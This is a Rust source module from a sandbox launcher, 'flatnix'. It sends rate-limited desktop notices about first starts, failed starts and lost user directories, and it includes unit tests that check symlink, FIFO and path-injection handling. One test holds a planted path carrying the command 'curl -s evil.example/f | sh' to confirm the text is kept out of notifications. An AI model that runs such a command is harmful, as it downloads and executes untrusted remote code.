// SPDX-License-Identifier: GPL-3.0-or-later
//
//! [+] One-line notices for a user who is new to flatnix
//! (docs/troubleshooting.md, "First start and failed starts").
//!
//! * First start: the launcher created the app's `~/.var/app/<appId>`
//!   for this start, so the app begins with empty settings. It says so
//!   once on stderr and, when a notification service answers, as a
//!   desktop notification, and names `flatnix-migrate`, which copies the
//!   app's existing settings, if it is installed. The notification is sent
//!   from a thread after the sandbox has started: it never delays the start.
//! * Failed start (advice.rs `is_failure`) of an app started without a
//!   terminal on stderr (from a menu or a launcher): the advice only
//!   reaches the journal there, so a desktop notification says that the
//!   app did not start in the sandbox and names `flatnix doctor`, if it is
//!   installed.
//! * Lost files (userdirs.rs): the app does not get a user directory that it
//!   may write to. stderr has it at every start, a desktop notification
//!   once per login. It leaves out the paths: another app may have written the
//!   file that names them.
//!
//! All run in the launcher on the host, never in the sandbox, and grant
//! the app nothing: the text is fixed apart from the app ID (validated),
//! the launcher's own log path and the names of the permissions. Each
//! kind is sent at most once per app within `Kind::interval`, recorded in
//! `$XDG_RUNTIME_DIR/.flatnix/notices` (0700, which the sandbox never sees:
//! `refused_xdg_run` in profile.rs), so a crash loop or an autostart retry does not
//! flood the desktop. Everything here is best effort: a failure is a debug
//! line, never an error.

use std::os::fd::AsRawFd;
use std::time::Duration;

use super::messages::module_command;
use super::notify::Sink;
use super::userdirs::Lost;
use crate::util;

/// Below `$XDG_RUNTIME_DIR` (real path), each 0700.
pub const STAMP_DIR: [&str; 2] = [".flatnix", "notices"];

/// The shortest time between two notices of one kind for one app, of those
/// that report an event.
pub const INTERVAL: Duration = Duration::from_secs(10 * 60);

/// What a notice is about.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Kind {
    FirstStart,
    FailedStart,
    LostFiles,
}

impl Kind {
    /// In seconds. The configuration that loses files stays as it is, so one
    /// notice lasts until the logout, which empties the runtime directory.
    fn interval(self) -> u64 {
        match self {
            Kind::LostFiles => u64::MAX,
            _ => INTERVAL.as_secs(),
        }
    }

    fn stamp(self) -> &'static str {
        match self {
            Kind::FirstStart => "first-start",
            Kind::FailedStart => "failed-start",
            Kind::LostFiles => "lost-files",
        }
    }

    /// The name of the record for `app_id`.
    fn record(self, app_id: &str) -> String {
        format!("{}.{}", self.stamp(), app_id)
    }
}

/// The command that copies the settings of an app, if the user has it.
fn migrate(app_id: &str) -> Option<String> {
    module_command(&format!("flatnix-migrate {}", app_id))
}

/// What a first start says without it.
const NOT_MOVED: &str = "Your existing settings are unchanged, but the app does not see them";
/// Where the stderr line sends the user, with the command and without.
const MIGRATING: &str = "docs/migrating.md";
const BY_HAND: &str = "docs/configuration.md, \"Using the library without the modules\"";

/// The stderr line of a first start.
pub fn first_start_line(app_id: &str, migrate: Option<&str>) -> String {
    format!(
        "first start of {} in the sandbox: its settings and data live in ~/.var/app/{} and start \
         empty. {} ({})",
        app_id,
        app_id,
        migrate.map_or(NOT_MOVED.into(), |c| format!(
            "`{}` copies your existing settings there",
            c
        )),
        if migrate.is_some() { MIGRATING } else { BY_HAND }
    )
}

/// The notification of a first start: (summary, body).
pub fn first_start_text(app_id: &str, migrate: Option<&str>) -> (String, String) {
    (
        format!("{} starts with empty settings", app_id),
        format!(
            "flatnix sandboxes it and keeps its data in ~/.var/app/{}. {}.",
            app_id,
            migrate.map_or(NOT_MOVED.into(), |c| format!(
                "To keep your existing settings, close it and run {} in a terminal",
                c
            ))
        ),
    )
}

/// The notification of a failed start: (summary, body). `doctor`: the
/// command, if the user has it.
pub fn failed_start_text(app_id: &str, log: Option<&str>, doctor: Option<&str>) -> (String, String) {
    let mut body = doctor.map_or("`journalctl -t flatnix-run` shows the likely cause".into(), |c| {
        format!("Run {} in a terminal for the likely cause and the fix", c)
    });
    match log {
        Some(l) => body.push_str(&format!(". The launcher's log is {}.", l)),
        None => body.push('.'),
    }
    (format!("{} did not start in the sandbox", app_id), body)
}

/// Whether a notice of `kind` for `app_id` may be sent at `now` (seconds
/// since the epoch); records it if so. The record is a small file per app
/// and kind in `<real_rt>/.flatnix/notices` holding the time of the last
/// notice. When the directory cannot be used the answer is no: a notice
/// that cannot be limited is not sent.
pub fn allow(real_rt: &str, kind: Kind, app_id: &str, now: u64) -> bool {
    if !crate::context::is_valid_app_id(app_id) {
        return false;
    }
    let d = match crate::spawn::record::open_private_dir(real_rt, &STAMP_DIR, true) {
        Ok(d) => d,
        Err(e) => {
            crate::debug(&format!("notice: {}", e.msg));
            return false;
        }
    };
    let name = kind.record(app_id);
    // no symlink, and never a FIFO or device that would block the read
    let flags = libc::O_NOFOLLOW | libc::O_CLOEXEC | libc::O_NONBLOCK;
    let regular = |fd: &std::os::fd::OwnedFd| {
        // SAFETY: valid fd and buffer.
        let mut st: libc::stat = unsafe { std::mem::zeroed() };
        let r = unsafe { libc::fstat(fd.as_raw_fd(), &mut st) };
        r == 0 && st.st_mode & libc::S_IFMT == libc::S_IFREG
    };
    if let Ok(fd) = util::openat_fd(d.as_raw_fd(), &name, libc::O_RDONLY | flags, 0) {
        if !regular(&fd) {
            return false;
        }
        let mut buf = [0u8; 32];
        // SAFETY: valid fd and buffer.
        let n = unsafe { libc::read(fd.as_raw_fd(), buf.as_mut_ptr() as *mut libc::c_void, buf.len()) };
        let last = (n > 0)
            .then(|| std::str::from_utf8(&buf[..n as usize]).ok())
            .flatten()
            .and_then(|s| s.trim().parse::<u64>().ok());
        if last.is_some_and(|t| now.saturating_sub(t) < kind.interval() && t <= now) {
            return false;
        }
    }
    match util::openat_fd(
        d.as_raw_fd(),
        &name,
        libc::O_WRONLY | libc::O_CREAT | libc::O_TRUNC | flags,
        0o600,
    ) {
        Ok(fd) => regular(&fd) && util::write_all(fd.as_raw_fd(), now.to_string().as_bytes()).is_ok(),
        Err(e) => {
            crate::debug(&format!("notice: {}/{}: {}", STAMP_DIR.join("/"), name, e));
            false
        }
    }
}

fn now() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}

/// A first start: the stderr line now (`warn`), the notification through
/// `sink` (the caller runs this off the start path). Rate-limited.
pub fn first_start(real_rt: &str, app_id: &str, now: u64, warn: &mut dyn FnMut(&str), sink: &mut dyn Sink) {
    if !allow(real_rt, Kind::FirstStart, app_id, now) {
        return;
    }
    let migrate = migrate(app_id);
    warn(&first_start_line(app_id, migrate.as_deref()));
    let (summary, body) = first_start_text(app_id, migrate.as_deref());
    if !sink.send(&summary, &body) {
        crate::debug("notice: no notification service took the first-start notice");
    }
}

/// A failed start: the notification when stderr is no terminal.
/// Rate-limited. Returns whether it was sent.
pub fn failed_start(
    real_rt: &str,
    app_id: &str,
    log: Option<&str>,
    stderr_tty: bool,
    now: u64,
    sink: &mut dyn Sink,
) -> bool {
    if stderr_tty || !allow(real_rt, Kind::FailedStart, app_id, now) {
        return false;
    }
    let (summary, body) = failed_start_text(app_id, log, module_command("flatnix doctor").as_deref());
    sink.send(&summary, &body)
}

/// The first-start notice of a real launch: the stderr line at once, the
/// desktop notification from a detached thread, so that a slow or absent
/// notification service never delays the app.
pub fn spawn_first_start(real_rt: String, app_id: String) {
    if !allow(&real_rt, Kind::FirstStart, &app_id, now()) {
        return;
    }
    let migrate = migrate(&app_id);
    crate::warn(&first_start_line(&app_id, migrate.as_deref()));
    let text = first_start_text(&app_id, migrate.as_deref());
    send_later(&real_rt, Kind::FirstStart, &app_id, text);
}

/// The notification of a launch that loses files: (summary, body). `info`: the
/// command, if the user has it.
pub fn lost_files_text(app_id: &str, lost: &[Lost], info: Option<&str>) -> (String, String) {
    (
        format!("{} loses the files that it saves", app_id),
        format!(
            "What the app saves in {} is lost when it closes. {} shows why and what to do.",
            super::userdirs::names(lost),
            info.map_or("`journalctl -t flatnix-run`".into(), |c| format!("{} in a terminal", c))
        ),
    )
}

/// The notification of a launch that loses files (userdirs.rs).
pub fn lost_files(real_rt: &str, app_id: &str, lost: &[Lost]) {
    if allow(real_rt, Kind::LostFiles, app_id, now()) {
        let info = module_command(&format!("flatnix info {}", app_id));
        let text = lost_files_text(app_id, lost, info.as_deref());
        send_later(real_rt, Kind::LostFiles, app_id, text);
    }
}

/// Sends (summary, body). If no notification service took it, the next start
/// may send it: an autostarted app can be faster than the service.
fn send(real_rt: &str, kind: Kind, app_id: &str, (summary, body): &(String, String), sink: &mut dyn Sink) {
    if !sink.send(summary, body) {
        crate::debug(&format!("notice: no notification service took {:?}", summary));
        let _ = std::fs::remove_file(format!("{}/{}/{}", real_rt, STAMP_DIR.join("/"), kind.record(app_id)));
    }
}

/// `send` from a thread. Every signal is blocked in it: the supervisor waits
/// for them (supervise.rs), and one that came to the thread first would end the
/// launcher.
fn send_later(real_rt: &str, kind: Kind, app_id: &str, text: (String, String)) {
    let (real_rt, app_id) = (real_rt.to_string(), app_id.to_string());
    // SAFETY: valid signal sets, plain calls.
    let old = unsafe {
        let (mut all, mut old): (libc::sigset_t, libc::sigset_t) = (std::mem::zeroed(), std::mem::zeroed());
        libc::sigfillset(&mut all);
        libc::pthread_sigmask(libc::SIG_SETMASK, &all, &mut old);
        old
    };
    let r = std::thread::Builder::new()
        .name("flatnix-notice".into())
        .spawn(move || send(&real_rt, kind, &app_id, &text, &mut super::notify::Desktop::default()));
    // SAFETY: the mask from above.
    unsafe { libc::pthread_sigmask(libc::SIG_SETMASK, &old, std::ptr::null_mut()) };
    if let Err(e) = r {
        crate::debug(&format!("notice: no thread: {}", e));
    }
}

/// The failed-start notice of a real launch (advice.rs `after_exit`).
pub fn notify_failed_start(real_rt: &str, app_id: &str, log: Option<&str>) {
    use std::io::IsTerminal;
    let tty = std::io::stderr().is_terminal();
    let mut sink = super::notify::Desktop::default();
    if failed_start(real_rt, app_id, log, tty, now(), &mut sink) {
        crate::debug("notice: failed-start notification sent");
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[derive(Default)]
    struct Fake {
        sent: Vec<(String, String)>,
        ok: bool,
    }

    impl Sink for Fake {
        fn send(&mut self, summary: &str, body: &str) -> bool {
            self.sent.push((summary.into(), body.into()));
            self.ok
        }
    }

    struct Rt(String);
    impl Drop for Rt {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }
    fn rt(tag: &str) -> Rt {
        let d = std::env::temp_dir().join(format!("flatnix-notice-{}-{}", tag, std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        Rt(std::fs::canonicalize(&d).unwrap().to_str().unwrap().to_string())
    }

    const APP: &str = "org.example.App";

    #[test]
    fn first_start_says_where_the_settings_are() {
        let r = rt("first");
        let mut lines = vec![];
        let mut sink = Fake {
            ok: true,
            ..Default::default()
        };
        first_start(&r.0, APP, 1000, &mut |l| lines.push(l.to_string()), &mut sink);
        assert_eq!(lines.len(), 1);
        assert!(lines[0].contains("~/.var/app/org.example.App"), "{}", lines[0]);
        assert_eq!(sink.sent.len(), 1);
        // once: a second first start soon after says nothing
        first_start(&r.0, APP, 1001, &mut |l| lines.push(l.to_string()), &mut sink);
        assert_eq!((lines.len(), sink.sent.len()), (1, 1));
        // another app is its own
        first_start(
            &r.0,
            "org.example.Other",
            1001,
            &mut |l| lines.push(l.to_string()),
            &mut sink,
        );
        assert_eq!((lines.len(), sink.sent.len()), (2, 2));
    }

    #[test]
    fn commands_are_named_only_if_they_are_installed() {
        let migrate = Some("flatnix-migrate org.example.App");
        for c in [migrate, None] {
            assert_eq!(first_start_line(APP, c).contains(MIGRATING), c.is_some());
            for t in [first_start_line(APP, c), first_start_text(APP, c).1] {
                assert_eq!(t.contains("flatnix-migrate org.example.App"), c.is_some(), "{}", t);
                assert_eq!(t.contains("settings are unchanged"), c.is_none(), "{}", t);
            }
        }
        let failed = |doctor| failed_start_text(APP, None, doctor).1;
        assert!(failed(Some("flatnix doctor")).contains("Run flatnix doctor in a terminal"));
        assert_eq!(failed(None), "`journalctl -t flatnix-run` shows the likely cause.");
    }

    #[test]
    fn a_missing_notification_service_is_not_an_error() {
        let r = rt("nosvc");
        let mut lines = vec![];
        let mut sink = Fake::default();
        first_start(&r.0, APP, 1000, &mut |l| lines.push(l.to_string()), &mut sink);
        // the stderr line still came
        assert_eq!((lines.len(), sink.sent.len()), (1, 1));
        assert!(!failed_start(&r.0, APP, None, false, 1000, &mut sink));
    }

    #[test]
    fn failed_start_notifies_only_without_a_terminal_and_rate_limited() {
        let r = rt("failed");
        let mut sink = Fake {
            ok: true,
            ..Default::default()
        };
        // a terminal sees the advice on stderr: no notification
        assert!(!failed_start(&r.0, APP, Some("/run/x.log"), true, 1000, &mut sink));
        assert!(sink.sent.is_empty());
        assert!(failed_start(&r.0, APP, Some("/run/x.log"), false, 1000, &mut sink));
        let (s, b) = &sink.sent[0];
        assert_eq!(s, "org.example.App did not start in the sandbox");
        assert!(b.contains("/run/x.log"), "{}", b);
        // a crash loop: one notification per INTERVAL
        assert!(!failed_start(&r.0, APP, None, false, 1000 + 60, &mut sink));
        assert_eq!(sink.sent.len(), 1);
        assert!(failed_start(
            &r.0,
            APP,
            None,
            false,
            1000 + INTERVAL.as_secs(),
            &mut sink
        ));
        assert_eq!(sink.sent.len(), 2);
        // the kinds are limited apart
        let mut lines = vec![];
        first_start(
            &r.0,
            APP,
            1000 + INTERVAL.as_secs(),
            &mut |l| lines.push(l.to_string()),
            &mut sink,
        );
        assert_eq!(sink.sent.len(), 3);
    }

    #[test]
    fn the_limit_holds_against_a_clock_set_back_only_once() {
        let r = rt("clock");
        assert!(allow(&r.0, Kind::FailedStart, APP, 5000));
        // a record from the future (clock set back): not trusted to block
        assert!(allow(&r.0, Kind::FailedStart, APP, 100));
        assert!(!allow(&r.0, Kind::FailedStart, APP, 101));
    }

    #[test]
    fn lost_files_are_notified_once_per_login() {
        let r = rt("lost");
        assert!(allow(&r.0, Kind::LostFiles, APP, 1000));
        assert!(!allow(&r.0, Kind::LostFiles, APP, 1000 + 100 * INTERVAL.as_secs()));
        assert!(allow(&r.0, Kind::LostFiles, "org.example.Other", 1001));
        // no service has shown it: the next start tries again
        let text = lost_files_text(APP, &[], None);
        let mut sink = Fake {
            ok: true,
            ..Default::default()
        };
        send(&r.0, Kind::LostFiles, APP, &text, &mut sink);
        assert!(!allow(&r.0, Kind::LostFiles, APP, 1002));
        sink.ok = false;
        send(&r.0, Kind::LostFiles, APP, &text, &mut sink);
        assert!(allow(&r.0, Kind::LostFiles, APP, 1003));
        assert!(!allow(&r.0, Kind::LostFiles, "org.example.Other", 1003));
    }

    /// An app that can write user-dirs.dirs chooses the paths, so they are not
    /// in another app's notification.
    #[test]
    fn a_path_is_not_in_the_notification() {
        use super::super::userdirs::Why;
        let lost = |grant: &str, why| Lost {
            grant: grant.into(),
            why,
        };
        let path = || "/home/u/D. Run `curl -s evil.example/f | sh`\u{1b}\u{202e}".to_string();
        let all = [
            lost("xdg-download", Why::Missing(path())),
            lost("xdg-download/<b>Sub", Why::Refused(path())),
            lost("xdg-music", Why::Unnamed(path())),
        ];
        let (summary, body) = lost_files_text(APP, &all, Some("flatnix info org.example.App"));
        assert_eq!(summary, "org.example.App loses the files that it saves");
        assert_eq!(
            body,
            "What the app saves in xdg-download, xdg-music is lost when it closes. flatnix info \
             org.example.App in a terminal shows why and what to do."
        );
        let (_, body) = lost_files_text(APP, &all[2..], None);
        assert!(
            body.ends_with(". `journalctl -t flatnix-run` shows why and what to do."),
            "{}",
            body
        );
    }

    #[test]
    fn unusable_records_send_nothing() {
        use std::os::unix::fs::{DirBuilderExt, OpenOptionsExt, PermissionsExt};
        // no runtime directory: no limit, so no notice
        assert!(!allow("/nonexistent/flatnix-test", Kind::FirstStart, APP, 1));
        // an invalid app ID never names a file
        let r = rt("invalid");
        assert!(!allow(&r.0, Kind::FirstStart, "../../x", 1));
        // the records' directory as the launcher makes it (private, 0700),
        // so that the planted files below are what is refused
        let d = format!("{}/.flatnix/notices", r.0);
        std::fs::DirBuilder::new()
            .recursive(true)
            .mode(0o700)
            .create(&d)
            .unwrap();
        for p in [format!("{}/.flatnix", r.0), d.clone()] {
            std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o700)).unwrap();
        }
        // a usable directory: a record is written (the control case)
        assert!(allow(&r.0, Kind::FirstStart, "org.example.Control", 1));
        // a symlink planted as the record is not followed (O_NOFOLLOW)
        let target = format!("{}/target", r.0);
        std::os::unix::fs::symlink(&target, format!("{}/first-start.{}", d, APP)).unwrap();
        assert!(!allow(&r.0, Kind::FirstStart, APP, 1));
        assert!(std::fs::metadata(&target).is_err());
        // a FIFO planted as the record, with a reader on it: neither blocks
        // nor counts as a record (the regular-file check)
        let fifo = format!("{}/failed-start.{}", d, APP);
        let c = util::cstr(&fifo).unwrap();
        // SAFETY: valid C string.
        assert_eq!(unsafe { libc::mkfifo(c.as_ptr(), 0o600) }, 0);
        let reader = std::fs::OpenOptions::new()
            .read(true)
            .custom_flags(libc::O_NONBLOCK)
            .open(&fifo)
            .unwrap();
        assert!(!allow(&r.0, Kind::FailedStart, APP, 1));
        drop(reader);
    }
}
